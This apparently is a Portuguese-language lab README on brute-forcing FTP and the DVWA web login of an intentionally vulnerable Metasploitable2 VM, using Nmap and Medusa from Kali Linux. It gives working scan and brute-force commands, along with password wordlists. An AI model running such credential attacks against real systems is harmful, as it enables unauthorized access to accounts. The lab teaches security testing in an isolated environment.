# Laboratório ataque de força bruta com Medusa e Kali Linux

O objetivo deste repositório é compartilhar conhecimento sobre Pentest e análise de vulnerabilidades em um ambiente controlado usando máquinas virtuais e ferramentas open source.

## Requisitos de software

- [VirtualBox](https://www.virtualbox.org/wiki/Downloads)
- [Kali Linux](https://www.kali.org/get-kali/#kali-platforms)
- [Metasploitable2 (Linux)](https://sourceforge.net/projects/metasploitable/files/Metasploitable2/)

## O que é o VirtualBox?

O [Oracle VirtualBox](https://www.virtualbox.org/) é um hipervisor open source (com pacotes base sob [GPLv3](https://www.virtualbox.org/wiki/GPLv3)) que permite rodar máquinas virtuais isoladas — como Kali Linux e alvos de teste — em um único computador, viabilizando laboratórios seguros e reproduzíveis de Pentest, análise de vulnerabilidades e testes com Medusa sem expor seu sistema principal.

## O que é o Kali Linux?

Kali Linux é uma distribuição Linux *open source* baseada em Debian, mantida pela [OffSec](https://www.offsec.com/community/?utm_source=kali&utm_medium=web&utm_campaign=www#projects), que reúne centenas de ferramentas pré-configuradas para *pentest*, análise de vulnerabilidades e auditoria de segurança em ambientes controlados.

## O que é o Metasploitable2?

O **Metasploitable2** é uma máquina virtual Linux intencionalmente vulnerável usada como alvo seguro em laboratórios de Pentest para testar exploração, enumeração e ataques (como força bruta com Medusa) sem expor sistemas reais.

## O que é o Medusa?

O [Medusa](http://foofus.net/?page_id=51) é uma ferramenta open source rápida, modular e altamente paralela de ataque de força bruta para serviços de rede, amplamente utilizada em testes de invasão (Pentest) para auditar credenciais de acesso remotamente em múltiplos hosts, usuários e senhas de forma simultânea.

## O ambiente do laboratório

Usaremos 2 máquinas virtuais numa rede isolada para simular todos os ataques, a máquina atacante executando o Kali Linux e a máquina alvo executando o Metasploitable2 (Linux).

## Preparando o ambiente

A ajuda para preparar o ambiente de testes do laborário com Medusa e Kali Linux é apenas para Windows, mas tudo isso pode ser feito em outros sistemas também como Linux ou macOS.

## Preparando o VirtualBox

1. **Baixe o instalador:** Acesse a [página de downloads do VirtualBox](https://www.virtualbox.org/wiki/Downloads) e baixe a versão para **Windows hosts**.
2. **Instale:** Execute o arquivo `.exe` e clique em **Next** mantendo as opções padrão até concluir em **Install** e **Finish**.
   > *Obs:* É normal a internet oscilar por alguns segundos durante a instalação devido à criação dos adaptadores de rede virtuais.
3. **Valide:** Abra o VirtualBox. Se a janela principal carregar sem erros, o ambiente está pronto para importar as VMs do laboratório.

## Preparando a vm com Kali Linux

A forma mais rápida de subir o Kali Linux no VirtualBox é utilizando a imagem oficial pré-configurada (não requer instalação manual do sistema).

### 1. Pré-requisitos

- Ter o [VirtualBox para Windows](https://www.virtualbox.org/wiki/Downloads) instalado.

### 2. Downloads necessários

- Baixe a imagem do Kali Linux para VirtualBox na [página oficial de downloads](https://www.kali.org/get-kali/#kali-virtual-machines) (selecione a arquitetura **64-bit** e a opção **VirtualBox**).

### 3. Importando a máquina virtual

1. Extraia o arquivo `.7z` baixado do Kali Linux (usando [7-Zip](https://www.7-zip.org/) ou WinRAR) para uma pasta de fácil acesso.
2. Abra a pasta extraída e dê um **duplo clique** no arquivo azul de ícone do VirtualBox (`.vbox`).
   - *Alternativa:* Abra o VirtualBox, clique em **Máquina > Adicionar** e selecione o arquivo `.vbox`.

### 4. Configurando a Rede Isolada (Recomendado para o laboratório)

Para que o Kali consiga se comunicar com a máquina alvo de forma isolada e segura:

1. Com a vm `Kali Linux` selecionada no VirtualBox, clique em **Configurações (ícone de engrenagem)**.
2. No menu esquerdo, clique em **Rede**.
3. Na aba **Adaptador 1**, selecione **`Placa de rede exclusiva de hospedeiro (host-only)`**.
4. Clique em **OK** para salvar.

### 5. Iniciando o sistema

1. Selecione a vm do Kali Linux e clique em **Iniciar**.
2. Na tela de login, utilize as credenciais padrão:
   - **Usuário:** `kali`
   - **Senha:** `kali`

### 6. Alterando o teclado e idioma para Português Brasileiro

Por padrão, a imagem pré-configurada do Kali Linux inicia com teclado e idioma em inglês. Para ajustar ambos para o padrão brasileiro, abra o **Terminal** e siga os passos abaixo:

1. **Configurar o teclado para ABNT2 (com `ç`):**
   - Abra o **Terminal** e execute: `sudo dpkg-reconfigure keyboard-configuration`
   - Modelo do teclado: Mantenha Generic 105-key PC.
   - País de origem: Selecione Portuguese (Brazil).
   - Layout do teclado: Selecione Portuguese (Brazil) novamente.
   - Nas telas seguintes (tecla AltGr, Compose e Ctrl+Alt+Backspace), apenas pressione Enter para manter o padrão.
   - (Opcional — aplicar na sessão atual sem reiniciar, no terminal, execute: `setxkbmap -model abnt2 -layout br`)
2. **Alterar o idioma do sistema:**
   - No **Terminal*, execute: `sudo dpkg-reconfigure locales`
   - Use as setas do teclado para localizar **pt_BR.UTF-8 UTF-8**, pressione a Barra de Espaço para marcar (&&) e tecle Enter.
   - Na tela seguinte, selecione **pt_BR.UTF-8** como idioma padrão do sistema e pressione Enter.
3. **Reiniciar a VM para aplicar as alterações:**
   - No **Terminal**, execute: `sudo reboot`
   - Ao voltar no login, se o sistema perguntar sobre renomear pastas padrão (como Desktop e Downloads), prefira Manter nomes antigos para evitar espaços e acentos em caminhos de scripts e wordlists.

## Preparando a vm com Metasploitable2 (Linux)

Como o Metasploitable2 já é distribuído como uma máquina virtual pronta, não é necessário fazer a instalação do sistema operacional — basta importar o arquivo do disco no VirtualBox.

### 1. Pré-requisitos

- Ter o [VirtualBox para Windows](https://www.virtualbox.org/wiki/Downloads) instalado.
- Ter o arquivo compactado do Metasploitable2 (metasploitable-linux-2.0.0.zip).

### 2. Download e Extração

1. Clique com o botão direito no arquivo `.zip` baixado e escolha **Extrair tudo...** (ou use o 7-Zip/WinRAR) para uma pasta de fácil acesso (ex: `C:\VMs\Metasploitable2`).

### 3. Criação da VM no VirtualBox

1. Abra o **VirtualBox** e clique no botão **Novo** (ícone azul).
2. Preencha os dados básicos e clique em **Avançar**:
   - **Nome:** `Metasploitable2`
   - **Tipo:** `Linux`
   - **Versão:** `Ubuntu (64-bit)` (ou `Ubuntu (32-bit)` caso seu sistema não suporte 64-bit).
3. Em **Hardware**, defina a **Memória Base** para `1024 MB` (1 GB) — é o suficiente — e mantenha `1` CPU. Clique em **Avançar**.
4. Em **Disco Rígido Virtual**, selecione a opção **Utilizar um arquivo de disco rígido virtual existente**.
5. Clique no ícone de **pasta** ao lado da caixa de seleção, depois clique em **Acrescentar**.
6. Navegue até a pasta onde você extraiu os arquivos, selecione o arquivo **`Metasploitable.vmdk`** e clique em **Abrir**.
7. Selecione o arquivo na lista, clique em **Escolher**, depois em **Finalizar**.

### 4. Configurando a Rede Isolada
>
> **Importante:** O Metasploitable2 é propositalmente vulnerável. **Nunca** o conecte diretamente à sua rede doméstica ou à internet.

1. Com a vm `Metasploitable2` selecionada no VirtualBox, clique em **Configurações (ícone de engrenagem)**.
2. No menu esquerdo, clique em **Rede**.
3. Na aba **Adaptador 1**:
   - Marque **Habilitar Placa de Rede**.
   - Em **Ligado a:** selecione **`Placa de rede exclusiva de hospedeiro (host-only)`** (a mesma usada na sua vm do Kali Linux).
   - *Atenção:* Certifique-se de que o **Nome** da rede seja exatamente o mesmo configurado na VM do Kali Linux para que elas possam se comunicar.
4. Clique em **OK** para salvar.

### 5. Primeiro Acesso e Verificação

1. Clique em **Iniciar** para ligar a vm.
2. Quando o terminal pedir o login, digite:
   - **Login:** `msfadmin`
   - **Senha:** `msfadmin` *(os caracteres não aparecem enquanto você digita)*.
3. Digite o comando abaixo para descobrir o IP da máquina alvo (você precisará dele para os ataques com o Medusa):

   ```bash
   ip -4 -o a | grep eth0
   ```

## Escaneando a rede com Nmap

Para descobrir os dispositivos ativos (*host discovery*) na rede usamos o comando Ping Scan (`-sn`) do Nmap.

Por enquanto não estamos preocupados em escanear portas abertas, queremos descobrir possíveis alvos na rede.

```bash
sudo nmap -sn 192.168.56.0/24
```

![Descoberta do alvo](images/lab-kali-linux_22_12_2026_02_34_52_nmap-host-discovery.png)

- Rode o comando com sudo para que o Nmap use requisições ARP (o método mais rápido e preciso em redes locais, mesmo se o firewall estiver bloqueando pings ICMP)
- Observação: `192.168.56.0/24` é a sub-rede padrão criada pelo VirtualBox para redes Host-Only.

## Descobrindo serviços e versões

Continuamos usando Nmap para escanear o alvo `192.168.56.106` para descobrir os serviços e versões rodando nele, fazemos análise de vulnerabilidades a partir disso.

```bash
sudo nmap -sV -A 192.168.56.0/24
```

![Descoberta de serviços](images/lab-kali-linux_22_12_2026_03_00_12_nmap-services-discovery-p1.png)
![Descoberta de serviços](images/lab-kali-linux_22_12_2026_03_02_33_nmap-services-discovery-p2.png)
![Descoberta de serviços](images/lab-kali-linux_22_12_2026_03_04_13_nmap-services-discovery-p3.png)
![Descoberta de serviços](images/lab-kali-linux_22_12_2026_03_05_19_nmap-services-discovery-p4.png)

- `-sV`: Detecta a versão dos serviços abertos.
- `-A`: Ativa detecção de sistema operacional, scripts padrão e traceroute.

## Criando wordlists

A idéia é simular um cenário realista de auditoria de credenciais, utilizando combinações de técnicas de força bruta, sem depender de bases de credenciais vazadas.

Para isso foram criadas duas wordlists específicas para testar a autenticação com serviços que vamos usar força bruta com o Medusa:

- [users.txt](files/users.txt): lista com 320 nomes de usuários.
- [passwords.txt](files/passwords.txt): lista com 650 senhas candidatas, o que produz até 208.000 combinações.

Para transferir ambos arquivos para a vm Kali Linux você pode habilitar transferências de arquivos via área de transferência (**menu Dispositivos > Área de transferência compartilhada > Enable Clipboard File Transfers**), seleciona e copia o arquivo em seu computador e cola dentro de alguma pasta no sistema de arquivos da vm Kali Linux.

Segue uma tabela comparativa das técnicas utilizadas nestas wordlists.

| Técnica           | users.txt | passwords.txt |
| ----------------- | --------- | ------------- |
| Dicionário        | Sim       | Sim           |
| Permutação        | Sim       | Sim           |
| Mangling rules    | Parcial   | Sim           |
| Junção de listas  | Não       | Sim           |

Você poderá conferir o conteúdo das wordlists, se quiser.

Confira a quantidade de entradas:

```bash
wc -l users.txt passwords.txt
```

Visualize algumas entradas:

```bash
head -20 users.txt
head -20 passwords.txt
```

Caso prefira criar suas próprias wordlists, segue uma versão enxuta com algumas poucas dezenas de usuários e senhas:

```bash
echo -e "root\nadmin\nadministrator\nmsfadmin\nuser\ntest\nguest\nftp\nftpuser\nwww-data\npostgres\nmysql\ntomcat\noracle\nbackup\nsupport\nservice\ndev\ndeveloper\nwebmaster\noperator\nmanager\nstudent\nkali\nvagrant\njenkins\nsamba\nproxy\nmail\nsyslog" > users.txt
```

```bash
echo -e "password\n123456\n12345678\nadmin\nadmin123\nroot\ntoor\nmsfadmin\nmsfadmin123\npassword123\nwelcome\nwelcome1\nqwerty\nletmein\nsecret\nchangeme\ntest\ntest123\nguest\nftp\nftp123\nlinux\nlinux123\nkali\nkali123\nmetasploitable\nubuntu\ndebian\npassw0rd\np@ssw0rd\nP@ssword123\nadmin2026\nsummer2026\niloveyou\nabc123\n123456789" > passwords.txt
```

## Ataque de força bruta no serviço ftp

Com o scan do Nmap sabemos que o serviço ftp está executando no alvo e sua porta (21) está aberta, podemos realizar um ataque de força bruta usando o Medusa.

![porta ftp aberta](images/lab-kali-linux_22_12_2026_03_00_12_nmap-services-discovery-p1_edited.png)

```bash
medusa -h 192.168.56.106 -U users.txt -P passwords.txt -M ftp -t 6 -f
```

Parâmetros:

- `-h`: endereço IP da máquina alvo.
- `-U`: arquivo de usuários.
- `-P`: arquivo de senhas.
- `-M` ftp: módulo de autenticação FTP.
- `-t 6`: seis tentativas paralelas.
- `-f`: interrompe a execução quando encontra uma credencial válida.

O ataque teve êxito encontrando 1 conta de usuário com acesso ao ftp.

![alt text](images/lab-kali-linux_22_12_2026_04_48_40_medusa-brute-force-ftp-p1.png)

Sabemos que o ftp está vulnerável, sabemos as credenciais de acesso, por fim realizamos o acesso e obtemos acesso para ler, copiar e escrever no ftp, usando as credenciais usuário = `msfadmin` e senha = `msfadmin`:

```bash
ftp 192.168.56.106
```

![ftp vulneravel](images/lab-kali-linux_22_12_2026_05_08_19_medusa-brute-force-ftp-p2.png)

![copiando arquivo](images/lab-kali-linux_22_12_2026_05_09_24_medusa-brute-force-ftp-p3.png)

## Ataque de força bruta no serviço http

O medusa suporta ataque de força bruta a aplicações web com formulários usando o módulo `web-form`, abaixo está a documentação (em inglês) de como usar esse módulo depois de executar o comando `medusa -M web-form -q`:

![documentação módulo web-form](images/lab-kali-linux_22_12_2026_21_27_32_medusa-brute-force-web-form.png)

A vm do Metasploitable2 expõe uma aplicação web chamada **DVWA**, disponível pela página index da vm (`http://192.168.56.106/`):

![aplicação web dvwa](images/lab-kali-linux_22_12_2026_21_37_30_metasploitable-dvwa.png)

O primeiro passo é inspecionar e entender como o formulário funciona e como é enviada a requisição.

![aplicação web dvwa](images/lab-kali-linux_22_12_2026_21_39_10_metasploitable2-dvwa-inspect-request.png)

Após inspecionar usando a ferramenta **Web Developer Tools** do Firefox, chegamos no comando do `medusa` para executar o ataque de força bruta na aplicação web:

```bash
medusa -h 192.168.56.106 \
-U users.txt \
-P passwords.txt \
-M web-form \
-m FORM:"dvwa/login.php" \
-m DENY-SIGNAL:"Login failed" \
-m FORM-DATA:"post?username=&password=&Login=Login" \
-t 6 \
-v 4
```

Parâmetros:

- `-h 192.168.56.106`: Define o host alvo
- `-U users.txt`: Define o uso dessa wordlist para preencher o campo usuário (username=)
- `-P passwords.txt`: Define o uso dessa wordlist para preencher o campo senha (password=)
- `-m FORM:"dvwa/login.php"`: O endereço do formulário
- `-m DENY-SIGNAL:"Login failed"`: Mensagem de falha identificando quando a requisição não foi bem sucedida
- `-m FORM-DATA:"post?username=&password=&Login=Login"`: Define método http e os parâmetros do formulário
- `-t 6`: Quantidade de threads simultâneas executando
- `-v 4`: Nível de verbosidade da execução do comando

**Resultado da simulação**: Ataque de força bruta **não concluído**, a aplicação faz redirecionamentos, o que **não é suportado pelo módulo web-form** em sua implementação do web-form.mod versão 2.1, utilizada pelo Medusa 2.3.

Após muito simular, investigar, entender o funcionamento da aplicação web **dvwa**, concluo que não é possível realizar o ataque de força bruta usando o medusa, abaixo detalho detalhes da investigação:

### Comparação das requisições

**Usando credenciais inválidas**, a aplicação segue o seguinte fluxo:

Tentativa de login: `POST /dvwa/login.php`

Aplicação rediciona

```http
HTTP/1.1 302 Found
Location: login.php
```

Aplicação executa `GET` após redirecionamento

```http
HTTP/1.1 200 OK
```

Incluindo a mensagem de erro na página

```html
<div class="message">Login failed</div>
```

**Usando credenciais válidas**, a aplicação segue o seguinte fluxo:

Tentativa de login: `POST /dvwa/login.php`

Aplicação rediciona

```http
HTTP/1.1 302 Found
Location: index.php
```

Aplicação executa `GET` após redirecionamento

```http
HTTP/1.1 200 OK
```

Incluindo a mensagem de sucesso na página

```html
<div class="message">
  You have logged in as 'admin'
</div>
```

Isso demonstra que temos dois indicadores distintos:

| Indicador | Autenticação |
| --------- | ------------ |
| Location: login.php | Inválida |
| Location: index.php | Válida |
| Login failed no HTML final | Inválida |
| You have logged in as 'admin' | Válida |

### Limitação do código fonte do Medusa

[Consultando](https://sources.debian.org/src/medusa/2.3-2/src/modsrc/web-form.c#L571) a implementação do `web-form.mod` versão 2.1, utilizada pelo Medusa 2.3.

Na função `tryLogin()`, o código contém esta verificação:

```c
  pTemp = (char*)index((char *)pReceiveBuffer, ' ');
  if ( !pTemp || strncmp(pTemp + 1, "200 OK", 6) != 0 )
  {
    writeError(ERR_ERROR, "The answer was NOT successfully received, understood, and accepted while trying %s %s: error code %.4s", szLogin, szPassword, pTemp);
    (*login)->iResult = LOGIN_RESULT_UNKNOWN;
    setPassResult(*login, szPassword);
    return MSTATE_EXITING;
  }
```

O comportamento é bastante restritivo: o módulo exige que a primeira linha da resposta seja 200 OK.

Somente depois dessa verificação ele procura o texto configurado em DENY-SIGNAL.

Ou seja, o módulo não chega a analisar o corpo HTML quando recebe 302 Found.
